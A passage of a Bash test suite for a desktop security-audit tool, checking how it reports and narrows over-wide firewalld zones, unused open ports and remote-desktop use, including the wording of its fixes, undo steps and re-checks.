          ui_checklist() { shift; while [[ $# -ge 3 ]]; do printf '%s=%s\n' "$1" "$(_ui_item_part "$2" 1)" >> "$W/fams-rows"; shift 3; done; }
          apply_change() { printf '%s\n' "$1" > "$W/fams-close.txt"; printf '%s\n' "${CHANGE_WARN[@]}" >> "$W/fams-close.txt"; }
          CURRENT_FINDING=""; CHANGE_WARN=()
          _fix_stale_entries "FedoraServer|3389/tcp|nothing listening now|port" "FedoraWorkstation|3389/tcp|nothing listening now|port" \
              "FedoraWorkstation|8765/tcp|nothing listening now|port"
          [[ "$(grep -c . "$W/fams-rows")" == 2 ]] && grep -q "^3389/tcp=nothing listening now · zone 'FedoraServer', zone 'FedoraWorkstation'" "$W/fams-rows" \
              && grep -qF '_fz_c1=1; _fc --zone=FedoraServer --remove-port=3389/tcp; }' "$W/fams-close.txt" \
              && grep -qF '_fc --permanent --zone=FedoraWorkstation --remove-port=3389/tcp; }' "$W/fams-close.txt" \
              && grep -qF "8765/tcp (zone 'FedoraWorkstation': the rules for 8765/tcp in zone FedoraWorkstation are not as its settings say)" "$W/fams-close.txt" \
              && ! grep -qF -- '--remove-port=8765/tcp' "$W/fams-close.txt" && echo "ports-one-row-per-port-all-zones" )
        unset -f apply_change
    )

    # A zone whose name has a space ("bad zone"): lib/fwreach.py shows it
    # "?"-masked ("bad?zone"), and the wide-zone fix leaves it out: manual
    # steps, said in the problem.
    (
        _have() { [[ "$1" == firewall-cmd ]]; }; _fw_running() { return 0; }
        _lan_ifaces() { printf 'eth0\n'; }
        FWR_FAKE_DEF=home2
        fwr_zones 'bad?zone|active,oddname|default|eth0|10.0.0.5|1|1025-65535/tcp|||1025-65535/tcp|' 'home2|default,active|default||||||mdns||' \
            'FedoraWorkstation|active|default|wlp3s0||0|1025-65535/tcp||ssh|1025-65535/tcp|'
        F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=()
        FINDINGS_FILE=""; CURRENT_CHECK=check_firewall; check_firewall > /dev/null 2>&1; CURRENT_CHECK=""
        [[ "${F_TITLE[0]:-}" == "The firewall lets in far more than this PC needs" && -z "${F_FIX[0]}" && "${F_AFTER[0]}" == *"(manual)" \
           && "${F_DETAIL[0]}" == *"The fix leaves these zones alone (manual steps): 'bad?zone': the name has characters"* ]] && echo "wide-zone-odd-name-left-to-manual"
        _lan_ifaces() { printf 'eth0\nwlp3s0\n'; }
        F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=()
        CURRENT_CHECK=check_firewall; check_firewall > /dev/null 2>&1; CURRENT_CHECK=""
        [[ "${F_FIX[0]:-}" == "fix_firewall_zone home2 FedoraWorkstation wlp3s0" && "${F_DETAIL[0]}" == *"The fix leaves these zones alone (manual steps): 'bad?zone'"* \
           && "${F_MANUAL[0]}" == *"firewall-cmd --zone=FedoraWorkstation --remove-port=1025-65535/tcp && firewall-cmd --permanent --zone=FedoraWorkstation --remove-port=1025-65535/tcp"* \
           && "${F_MANUAL[0]}" != *bad* ]] && echo "wide-zone-fix-leaves-odd-name"
        # Only bound to addresses (a network: wide), no connection has it: it
        # is reported with its name as shown, by hand, and no fix is offered.
        _lan_ifaces() { printf 'eth0\n'; }
        fwr_zones 'bad?zone|active,oddname|default||192.168.0.0/16|0|1025-65535/tcp|||1025-65535/tcp|' 'home2|default,active|default|eth0|||||mdns||'
        F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=()
        CURRENT_CHECK=check_firewall; check_firewall > /dev/null 2>&1; CURRENT_CHECK=""
        [[ ${#F_TITLE[@]} -eq 1 && "${F_TITLE[0]}" == "The firewall lets in far more than this PC needs" && -z "${F_FIX[0]}" && "${F_AFTER[0]}" == *"(manual)" \
           && "${F_DETAIL[0]}" == *"zone 'bad?zone' (for devices from 192.168.0.0/16) opens 1025-65535/tcp"* \
           && "${F_DETAIL[0]}" == *"The fix leaves these zones alone (manual steps): 'bad?zone'"* ]] \
            && echo "wide-source-zone-odd-name-reported-by-hand"
    )

    # A zone that accepts everything (target ACCEPT), or one made wide only
    # by an accept rich rule: the fix does not narrow it (manual steps, said
    # in the problem); no fix is offered for it alone.
    (
        _have() { [[ "$1" == firewall-cmd ]]; }; _fw_running() { return 0; }; _lan_ifaces() { printf 'eth0\n'; }
        FWR_FAKE_DEF=work
        fwr_zones 'work|default,active|ACCEPT|eth0||0|||||'
        F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=()
        FINDINGS_FILE=""; CURRENT_CHECK=check_firewall; check_firewall > /dev/null 2>&1; CURRENT_CHECK=""
        [[ "${F_TITLE[0]:-}" == "The firewall lets in far more than this PC needs" && "${F_SEV[0]}" == high && -z "${F_FIX[0]}" \
           && "${F_DETAIL[0]}" == *"zone 'work' accepts all incoming connections"* \
           && "${F_DETAIL[0]}" == *"'work': it accepts every connection (target ACCEPT)"* ]] && echo "wide-zone-accept-target-left-to-manual"
        fwr_zones 'work|default,active|default|eth0||0||1025-65535/tcp|||'
        F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=()
        CURRENT_CHECK=check_firewall; check_firewall > /dev/null 2>&1; CURRENT_CHECK=""
        [[ "${F_TITLE[0]:-}" == "The firewall lets in far more than this PC needs" && -z "${F_FIX[0]}" && "${F_AFTER[0]}" == *"(manual)" \
           && "${F_DETAIL[0]}" == *"zone 'work' opens 1025-65535/tcp by a rich rule"* \
           && "${F_DETAIL[0]}" == *"'work': only 1025-65535/tcp (an accept rich rule) makes it wide"* ]] && echo "wide-zone-rich-only-left-to-manual"
        # A zone a service makes wide too: narrowed, and what is left said.
        fwr_zones 'work|default,active|default|eth0||0|1025-65535/tcp 2000-3000/tcp|||1025-65535/tcp|'
        F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=()
        CURRENT_CHECK=check_firewall; check_firewall > /dev/null 2>&1; CURRENT_CHECK=""
        [[ "${F_FIX[0]:-}" == "fix_firewall_zone work work eth0" \
           && "${F_DETAIL[0]}" == *"These keep ports open too, and the fix does not change them (do it by hand): 'work': 2000-3000/tcp (a service)."* ]] \
            && echo "wide-zone-service-range-said"
        # A range opened twice: as a port entry and as a whole protocol,
        # both are removed (said once, nothing left); as a port entry and by
        # a service, the port entry is removed and the service's is said.
        fwr_zones 'work|default,active|default|eth0||0|1-65535/tcp 1-65535/tcp|||1-65535/tcp|tcp'
        F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=()
        CURRENT_CHECK=check_firewall; check_firewall > /dev/null 2>&1; CURRENT_CHECK=""
        [[ "${F_FIX[0]:-}" == "fix_firewall_zone work work eth0" && "$(_fwr_zone_wide_entries work)" == "port:1-65535/tcp protocol:tcp" \
           && -z "$(_fwr_zone_left work)" && "${F_DETAIL[0]}" == *"zone 'work' opens 1-65535/tcp "* \
           && "${F_DETAIL[0]}" != *"1-65535/tcp 1-65535/tcp"* && "${F_DETAIL[0]}" != *"keeps a zone wide"* ]] \
            && echo "wide-zone-port-and-protocol-both-removed"
        fwr_zones 'work|default,active|default|eth0||0|1025-65535/tcp 1025-65535/tcp||wide|1025-65535/tcp|'
        F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=()
        CURRENT_CHECK=check_firewall; check_firewall > /dev/null 2>&1; CURRENT_CHECK=""
        [[ "${F_FIX[0]:-}" == "fix_firewall_zone work work eth0" && "$(_fwr_zone_wide_entries work)" == "port:1025-65535/tcp" \
           && "${F_DETAIL[0]}" == *"These keep ports open too, and the fix does not change them (do it by hand): 'work': 1025-65535/tcp (a service)."* ]] \
            && echo "wide-zone-same-range-service-said"
        # The connections cannot be read: each zone bound to an interface is
        # checked as if a connection used it, and that is said.
        _lan_ifaces() { return 1; }
        FWR_FAKE_DEF=home
        fwr_zones 'home|default,active|default|||0|||||' 'work|active|default|eth0||0|1025-65535/tcp|||1025-65535/tcp|'
        F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=()
        CHECK_NOTE=(); CURRENT_CHECK=check_firewall; check_firewall > /dev/null 2>&1; CURRENT_CHECK=""
        [[ "${F_DETAIL[0]:-}" == *"zone 'work' opens 1025-65535/tcp"* \
           && "${CHECK_NOTE[*]}" == *"the network connections could not be read: every zone bound to an interface is checked"* ]] \
            && echo "wide-zone-found-when-connections-unread"
    )

    # A zone that cannot be read: check_firewall says so (a low problem of
    # its own) and does not count it as tight or wide. With nothing read at
    # all (the helper could not ask firewalld), one problem says so.
    (
        _have() { [[ "$1" == firewall-cmd ]]; }; _fw_running() { return 0; }
        _lan_ifaces() { printf 'eth0\n'; }; _others_local() { echo 1; }
        FWR_FAKE_DEF=UZ
        fwr_zones 'UZ|default,active,unread|||||||||'
        F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=()
        CHECK_NOTE=(); FINDINGS_FILE=""; CURRENT_CHECK=check_firewall; check_firewall > /dev/null 2>&1; CURRENT_CHECK=""
        [[ ${#F_TITLE[@]} -eq 1 && "${F_TITLE[0]}" == "Could not check firewall zone UZ" && "${F_SEV[0]}" == low && -z "${F_FIX[0]}" \
           && "${F_MANUAL[0]}" == "firewall-cmd --zone=UZ --list-all" && "${F_DETAIL[0]}" == *"(the default zone)"* \
           && "${CHECK_NOTE[check_firewall]}" == *"zone UZ could not be read"* \
           && "$(grep -c 'could not be read' <<< "${CHECK_NOTE[check_firewall]}")" == 1 ]] && echo "unread-zone-noted-not-tight"
        # One of its rules cannot be read: said so, unless what was read is
        # wide already, which stays the problem (by hand, no fix).
        fwr_zones 'UZ|default,active,partly|default||||||||'
        F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=()
        CHECK_NOTE=(); CURRENT_CHECK=check_firewall; check_firewall > /dev/null 2>&1; CURRENT_CHECK=""
        [[ ${#F_TITLE[@]} -eq 1 && "${F_TITLE[0]}" == "Could not check firewall zone UZ" \
           && "${F_DETAIL[0]}" == "Some of the rules of the zone UZ (the default zone) could not be read, so"* ]] && echo "partly-read-zone-said"
        fwr_zones 'UZ|default,active,partly|default|||0|1025-65535/tcp|||1025-65535/tcp|'
        F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=()
        CHECK_NOTE=(); CURRENT_CHECK=check_firewall; check_firewall > /dev/null 2>&1; CURRENT_CHECK=""
        [[ ${#F_TITLE[@]} -eq 1 && "${F_TITLE[0]}" == "The firewall lets in far more than this PC needs" && -z "${F_FIX[0]}" \
           && "${F_DETAIL[0]}" == *"opens 1025-65535/tcp"*"some of its rules could not be read"* ]] && echo "partly-read-wide-zone-is-wide"
        _fwr_run() { printf 'S\tengine\tunavailable\tnft: exit 1\nS\tfirewalld\tunread\t\t\t\n'; }; _fwr_reset
        F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=()
        CHECK_NOTE=(); CURRENT_CHECK=check_firewall; check_firewall > /dev/null 2>&1; CURRENT_CHECK=""
        [[ ${#F_TITLE[@]} -eq 1 && "${F_TITLE[0]}" == "Could not check the firewall zones" && "${F_SEV[0]}" == low && -z "${F_FIX[0]}" ]] \
            && echo "zones-unread-without-helper"
    )

    # The wide zone of the smoke firewall (lib/fwreach.py on the stand-in
    # firewalld): its keep keys are byte for byte those 1.6 wrote for the
    # same zone, so a saved Expected entry still matches; the fix narrows it
    # in place.
    (
        KK="$W/kk-state"; rm -rf "$KK"; mkdir -p "$KK"; STATE_DIR="$KK"; KEPT_FILE=""
        k16=$(for a in "zone 'FedoraWorkstation' opens 1025-65535/udp 1025-65535/tcp" "zone 'FedoraWorkstation' services: dhcpv6-client samba-client ssh" "connection enp5s0"; do
                  _item_key "$a"; echo; done | grep -v '^$' | sort -u | paste -sd, -)
        printf 'check_firewall\tThe firewall lets in far more than this PC needs [%s]\t2026-11-01\t\tmedium\n' "$k16" > "$KK/expected"; chmod 600 "$KK/expected"
        _fwr_reset
        F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=()
        CHECK_NOTE=(); FINDINGS_FILE=""; CURRENT_CHECK=check_firewall; check_firewall > /dev/null 2>&1; CURRENT_CHECK=""
        k0="${F_KEYX[0]:-}"
        kept_load; CHECK_STATUS=(["check_firewall"]=fail); kept_apply > /dev/null 2>&1
        [[ "${F_TITLE[0]:-}" == "The firewall lets in far more than this PC needs" && "$k0" == "$k16" && "${F_STATE[0]}" == expected \
           && "${F_FIX[0]}" == "fix_firewall_zone FedoraWorkstation FedoraWorkstation enp5s0" \
           && "${F_DETAIL[0]}" == "zone 'FedoraWorkstation' opens 1025-65535/udp 1025-65535/tcp (on: enp5s0)."* \
           && "${F_MANUAL[0]}" != *bazzite-desktop* && "${F_MANUAL[0]}" != *--reload* ]] && echo "wide-zone-keys-as-1-6"
        [[ "${CHECK_NOTE[check_firewall]}" == *"firewalld is running; default zone: FedoraWorkstation"* \
           && "${CHECK_NOTE[check_firewall]}" == *"enp5s0: zone FedoraWorkstation"* ]] && echo "zone-notes-from-helper"
    )

    # Unused port entries come from the helper (E records): one it can map
    # is offered to the fix; one it cannot is left to manual steps.
    (
        _listeners() { printf 'tcp\t0.0.0.0\t22\tsshd\t600\n'; }
        fwr_fake closed
        FWR_FAKE_EXTRA=$'E\tFedoraWorkstation\t5000/tcp\tmanual\tthe rules for 5000/tcp in zone FedoraWorkstation are not as its settings say\nE\tFedoraWorkstation\t5001/tcp\tstale\t\nE\tFedoraWorkstation\t47990/tcp\tstale\t\n'
        F_SEV=(); F_TITLE=(); F_DETAIL=(); F_AFFECT=(); F_FIX=(); F_AFTER=(); CHECK_NOTE=(); _FEATURE_SEEN=()
        FINDINGS_FILE=""; CURRENT_CHECK=check_listening_services; check_listening_services > /dev/null 2>&1; CURRENT_CHECK=""
        ui=-1
        for uk in "${!F_TITLE[@]}"; do [[ "${F_TITLE[uk]}" == "The firewall opens 2 port(s) that nothing uses" ]] && ui=$uk; done
        [[ $ui -ge 0 && "${F_FIX[ui]}" == "fix_close_ports FedoraWorkstation"*"5001/tcp"* && "${F_FIX[ui]}" != *5000* \
           && "${F_DETAIL[ui]}" == *"5000/tcp (zone 'FedoraWorkstation')"* && "${F_DETAIL[ui]}" == *"The fix leaves these alone"*"5000/tcp (zone 'FedoraWorkstation': the rules for 5000/tcp"* \
           && "${F_MANUAL[ui]}" != *--reload* ]] && echo "unused-port-entries-from-helper"
    )

    # A wide zone bound to addresses (192.168.0.0/16 to FedoraWorkstation,
    # the connection on a tight zone) counts like a connection's zone: the
    # finding names it and its addresses, and the fix narrows that zone in
    # place (its addresses stay bound to it). One bound to 'trusted' is
    # high, and left to manual steps. lib/fwreach.py's Z records say which
    # sources are single devices (a /24 is the whole network).
    (
        _have() { [[ "$1" == firewall-cmd ]]; }; _fw_running() { return 0; }
        ip() { printf '3: wlp3s0    inet 192.168.1.50/24 brd 192.168.1.255 scope global dynamic wlp3s0\n'; }
        _lan_ifaces() { printf 'wlp3s0\n'; }
        _listeners() { :; }; _media_servers() { :; }
        expected_pick() { local -n _xo="$1"; _xo=(); return 0; }
        apply_change() { printf '%s\n' "$1" > "$W/srcz-fix.txt"; printf '%s\n' "$2" > "$W/srcz-undo.txt"; }
        FWR_FAKE_DEF=home2
        home2='home2|default,active|default|wlp3s0||0||||mdns||'
        srcz_run() {
            fwr_zones "$home2" "$@"
            F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=()
            FINDINGS_FILE=""; USE_PORTABLE=0; CURRENT_CHECK=check_firewall; check_firewall; CURRENT_CHECK=""
        }
        srcz_run 'FedoraWorkstation|active|default||192.168.0.0/16|0|1025-65535/udp 1025-65535/tcp||ssh|1025-65535/udp 1025-65535/tcp|'
        # The zone's problem is said once (not again in the note on sources).
        d="${F_DETAIL[0]:-}"; rest="${d#*opens 1025-65535/udp 1025-65535/tcp}"
        [[ "${F_TITLE[0]:-}" == "The firewall lets in far more than this PC needs" && "${F_SEV[0]}" == medium && ${#F_TITLE[@]} -eq 1 \
           && "$d" == *"zone 'FedoraWorkstation' (for devices from 192.168.0.0/16) opens 1025-65535/udp 1025-65535/tcp"* \
           && "$d" == *"(for devices from 192.168.0.0/16 (zone 'FedoraWorkstation'))"* \
           && "$rest" != *"1025-65535"* && "$d" != *"get the zone 'FedoraWorkstation' instead"* \
           && "$d" != *"devices on your own network do not get it"* && "${F_FIX[0]}" == "fix_firewall_zone home2 FedoraWorkstation" \
           && "${F_MANUAL[0]}" == *"firewall-cmd --zone=FedoraWorkstation --remove-port=1025-65535/tcp && firewall-cmd --permanent --zone=FedoraWorkstation --remove-port=1025-65535/tcp"* ]] \
            && echo "source-zone-wide-is-a-finding"
        # The fix narrows the zone in place: no source moves, no new zone,
        # no reload; the undo puts the ranges back.
        CHANGE_WARN=(); CHANGE_AFTER=""; rm -f "$W/srcz-fix.txt" "$W/srcz-undo.txt"
        fix_firewall_zone home2 "FedoraWorkstation"
        grep -qF '{ _fz_c1=1; _fc --zone=FedoraWorkstation --remove-port=1025-65535/udp; }' "$W/srcz-fix.txt" \
            && ! grep -qF -- '--remove-service=ssh' "$W/srcz-fix.txt" \
            && ! grep -q -- '-source\|--reload\|--new-zone\|--set-default-zone\|nmcli' "$W/srcz-fix.txt" "$W/srcz-undo.txt" \
            && grep -qxF '_fc --permanent --zone=FedoraWorkstation --add-port=1025-65535/tcp || true' "$W/srcz-undo.txt" \
            && [[ "$CHANGE_AFTER" == "zone 'FedoraWorkstation' allows: services ssh"* ]] \
            && echo "source-zone-narrowed-in-place"
        # Bound to 'trusted' (target ACCEPT) with a network: high, and left to
        # manual steps (no fix when it is the only wide zone).
        srcz_run 'trusted|active|ACCEPT||192.168.0.0/16|0|||||'
        t1=0
        [[ "${F_SEV[0]:-}" == high && ${#F_TITLE[@]} -eq 1 && -z "${F_FIX[0]}" && "${F_DETAIL[0]}" == *"zone 'trusted' (for devices from 192.168.0.0/16) accepts all incoming connections"* \
           && "${F_DETAIL[0]}" == *"The fix leaves these zones alone (manual steps): 'trusted': it accepts every connection (target ACCEPT)"* \
           && "${F_AFTER[0]}" == *"(manual)" ]] && t1=1
        # Single devices bound to a wide zone: let in on purpose, a low
        # problem of its own with manual steps only. A /24 (here the PC's
        # own network, every device at home) is the wide finding, with the fix.
        srcz_run 'trusted|active|ACCEPT||192.168.1.20|1|||||'
        t2=0
        [[ ${#F_TITLE[@]} -eq 1 && "${F_SEV[0]:-}" == low && "${F_TITLE[0]}" == "A few devices get a wide firewall zone" && -z "${F_FIX[0]}" \
           && "${F_DETAIL[0]}" == *"zone 'trusted' (for devices from 192.168.1.20) accepts all incoming connections"* \
           && "${F_MANUAL[0]}" == *"firewall-cmd --permanent --zone=trusted --remove-source=192.168.1.20"* \
           && "${F_MANUAL[0]}" == *"firewall-cmd --permanent --zone=NEWZONE --add-source=192.168.1.20"* \
           && "${F_MANUAL[0]}" != *bazzite-desktop* ]] && t2=1
        srcz_run 'FedoraWorkstation|active|default||192.168.1.0/24|0|1025-65535/tcp|||1025-65535/tcp|'
        [[ $t1 -eq 1 && $t2 -eq 1 && ${#F_TITLE[@]} -eq 1 && "${F_SEV[0]:-}" == medium \
           && "${F_TITLE[0]}" == "The firewall lets in far more than this PC needs" && "${F_FIX[0]}" == "fix_firewall_zone home2 FedoraWorkstation" ]] \
            && echo "source-zone-trusted-high-and-left"
        # A wide zone bound to a few addresses that is also a connection's
        # zone, or the default zone no connection uses: the wide finding
        # has it (once), not also "a few devices".
        home2='home2|default,active|default|||0||||mdns||'
        srcz_run 'FedoraWorkstation|active|default|wlp3s0|192.168.1.20|1|1025-65535/tcp|||1025-65535/tcp|'
        a1=0
        [[ ${#F_TITLE[@]} -eq 1 && "${F_TITLE[0]}" == "The firewall lets in far more than this PC needs" \
           && "${F_DETAIL[0]}" == *"Devices from 192.168.1.20 get the zone 'FedoraWorkstation' too (it is also bound to those addresses)."* \
           && "$(grep -o "zone 'FedoraWorkstation' opens" <<< "${F_DETAIL[0]}" | grep -c .)" -eq 1 ]] && a1=1
        home2='home2|active|default|wlp3s0||0||||mdns||'; FWR_FAKE_DEF=FedoraWorkstation
        srcz_run 'FedoraWorkstation|default,active|default||192.168.1.20|1|1025-65535/tcp|||1025-65535/tcp|'
        [[ $a1 -eq 1 && ${#F_TITLE[@]} -eq 1 && "${F_TITLE[0]}" == "The firewall lets in far more than this PC needs" \
           && "${F_DETAIL[0]}" == *"the default zone 'FedoraWorkstation', which new connections get,"* \
           && "${F_DETAIL[0]}" == *"Devices from 192.168.1.20 get the zone 'FedoraWorkstation' too"* ]] && echo "source-zone-few-on-a-connection-said-once"
        home2='home2|default,active|default|wlp3s0||0||||mdns||'; FWR_FAKE_DEF=home2
        unset -f apply_change ip
    )

    # A fix's re-check leaves only what was ticked Expected in its list:
    # it is fixed, and says what it fixed and what is Expected. Remote
    # desktop is a feature: its port is high risk to close while in use.
    (
        KS="$W/exp4-state"; rm -rf "$KS"; mkdir -p "$KS"; STATE_DIR="$KS"; KEPT_FILE=""
        ui_msg() { :; }; ui_error() { :; }; log() { :; }; write_reports() { :; }; ui_busy_start() { :; }; ui_busy_stop() { :; }
        F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=()
        FINDINGS_FILE=""; CHECK_STATUS=(["check_t4"]=fail); CHECK_TITLE["check_t4"]="T4"
        CURRENT_CHECK=check_t4; finding medium "2 service(s) can be reached from your network" d m true; finding_keep_key "3389/tcp /usr/bin/krdpserver" "8765/tcp /usr/bin/python3"
        CURRENT_CHECK=""
        printf 'check_t4\t# service(s) can be reached from your network [3389/tcp /usr/bin/krdpserver]\t2026-12-17\t\tmedium\n' > "$KS/expected"; kept_load
        # After the fix only 3389 is left, which was ticked Expected.
        check_t4() { finding medium "1 service(s) can be reached from your network" d m true; finding_keep_key "3389/tcp /usr/bin/krdpserver"; }
        F_STATE[0]=fixed; SESSION_DONE=(0)
        verify_fixes
        [[ "${F_VERIFY[0]}" == verified && "${F_RECHECK[0]}" == "fixed: 8765/tcp /usr/bin/python3; Expected: 3389/tcp /usr/bin/krdpserver" \
           && "$(_verify_label 0)" == "checked again: fixed (fixed: 8765/tcp /usr/bin/python3; Expected: 3389/tcp /usr/bin/krdpserver)" ]] && echo "recheck-says-fixed-and-expected"
        # Remote desktop: 3389 (and AnyDesk's, RustDesk's ports) belong to it;
        # KDE's krdpserver running makes it "in use".
        USE_GAMING=0; USE_STREAMING=0; USE_SSH=0; USE_SHARING=0; USE_DEV=0; _FEATURE_SEEN=(); DESKTOP_USER=""
        # (The process runs a root's program from /usr.)
        # (A root's file named krdpserver under /usr, made for the test.)
        mkdir -p /usr/local/libexec/bsc-smoke; : > /usr/local/libexec/bsc-smoke/krdpserver
        mkdir -p "$KS/fx/proc/4242" "$KS/fx/proc/4343" "$KS/fx/proc/4444" "$KS/fx/home"
        ln -sfn /usr/local/libexec/bsc-smoke/krdpserver "$KS/fx/proc/4242/exe"
        printf 'x\n' > "$KS/fx/home/xrdp"; ln -sfn "$KS/fx/home/xrdp" "$KS/fx/proc/4343/exe"
        ln -sfn /usr/bin/true "$KS/fx/proc/4444/exe"
        pgrep() { [[ "$*" == "-x krdpserver" ]] && echo 4242; return 0; }
        [[ "$(_ports_affects "!" s 3389/tcp 7070/tcp 21116/tcp)" == "remote_desktop!|s" \
           && "$(AUDIT_ROOT="$KS/fx"; feature_status remote_desktop)" == in$'\t'"krdpserver is running" \
           && "$(AUDIT_ROOT="$KS/fx"; _port_close_risk 3389/tcp)" == "high|Closing it stops Remote desktop from other devices (in use here: krdpserver is running)." ]] \
            && echo "remote-desktop-feature"
        # A process named xrdp that runs some other file (any account can
        # start one): whether remote desktop is used cannot be told.
        _FEATURE_SEEN=()
        pgrep() { [[ "$*" == "-x xrdp" ]] && echo 4343; return 0; }
        [[ "$(AUDIT_ROOT="$KS/fx"; feature_status remote_desktop)" == unknown$'\t'"a program named xrdp is running, but not one installed with the system" ]] \
            && echo "remote-desktop-not-by-name-alone"
        # A process named xrdp that runs another program of the system (a
        # link named xrdp to /usr/bin/true): not remote desktop either.
        _FEATURE_SEEN=()
        pgrep() { [[ "$*" == "-x xrdp" ]] && echo 4444; return 0; }
        [[ "$(AUDIT_ROOT="$KS/fx"; feature_status remote_desktop)" == unknown$'\t'* ]] && echo "remote-desktop-the-program-itself"
        rm -rf /usr/local/libexec/bsc-smoke
    )

    # After a port fix: the re-check does not call Expected items "still";
    # the Apply page names only what the blocked ports affect; the undo
    # question is HTML in the window too.
    (
        KS="$W/exp5-state"; rm -rf "$KS"; mkdir -p "$KS"; STATE_DIR="$KS"; KEPT_FILE=""
        ui_msg() { :; }; ui_error() { :; }; log() { :; }
        F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=()
        FINDINGS_FILE=""
        printf 'check_t5\t# service(s) can be reached from your network [3389/tcp /usr/bin/krdpserver]\t2026-12-17\t\tmedium\n' > "$KS/expected"; kept_load
        check_t5() { finding medium "2 service(s) can be reached from your network" d m true; finding_keep_key "3389/tcp /usr/bin/krdpserver" "8765/tcp /usr/bin/python3"; }
        CHECK_TITLE["check_t5"]="T5"
        [[ "$(_recheck check_t5 | sed -n 2p | cut -f2)" == "2 service(s) can be reached from your network (still: 8765/tcp /usr/bin/python3; Expected: 3389/tcp /usr/bin/krdpserver)" ]] \
            && echo "recheck-still-leaves-out-expected"
        # The Apply page: 3389 (Remote desktop, in use) is ticked Expected and
        # stays open, so the page does not say it stops remote desktop.
        USE_GAMING=0; USE_STREAMING=0; USE_SSH=0; USE_SHARING=0; USE_DEV=0; _FEATURE_SEEN=(); DESKTOP_USER=""
        pgrep() { [[ "$*" == "-x krdpserver" ]]; }
        CURRENT_CHECK=check_t5; check_t5; CURRENT_CHECK=""; CURRENT_FINDING=0
        F_AFFECT[0]=$'remote_desktop!|Other devices can no longer reach it.\nsharing~|x'
        # (Earlier tests stubbed these; take the real ones.)
        eval "$(sed -n '/^apply_change() {/,/^}/p' "$HERE/../lib/fixes.sh")"
        eval "$(sed -n '/^ui_checklist() {/,/^}/p;/^ui_choice3() {/,/^}/p;/^_ui_dialog() {/,/^}/p' "$HERE/../lib/ui.sh")"
        _qml_ok() { return 0; }
        ui_app() { [[ "$1" == confirm ]] && printf '%s' "$2" > "$W/exp5-confirm.json"; [[ "$1" == choose ]] && printf '{"tags":["3389/tcp"]}'; [[ "$1" == confirm ]] && printf '{"choice":"skip"}'; return 0; }
        # lib/fwreach.py (a stand-in here): both ports open, blockable.
        # Lines of 1.6 are still taken; the zone in them is not used.
        ( fwr_fake open
          fix_close_ports "Z|3389/tcp|krdpserver (pid 1)|reject|3389/tcp /usr/bin/krdpserver" "Z|8765/tcp|python3 (pid 2)|reject|8765/tcp /usr/bin/python3" || true )
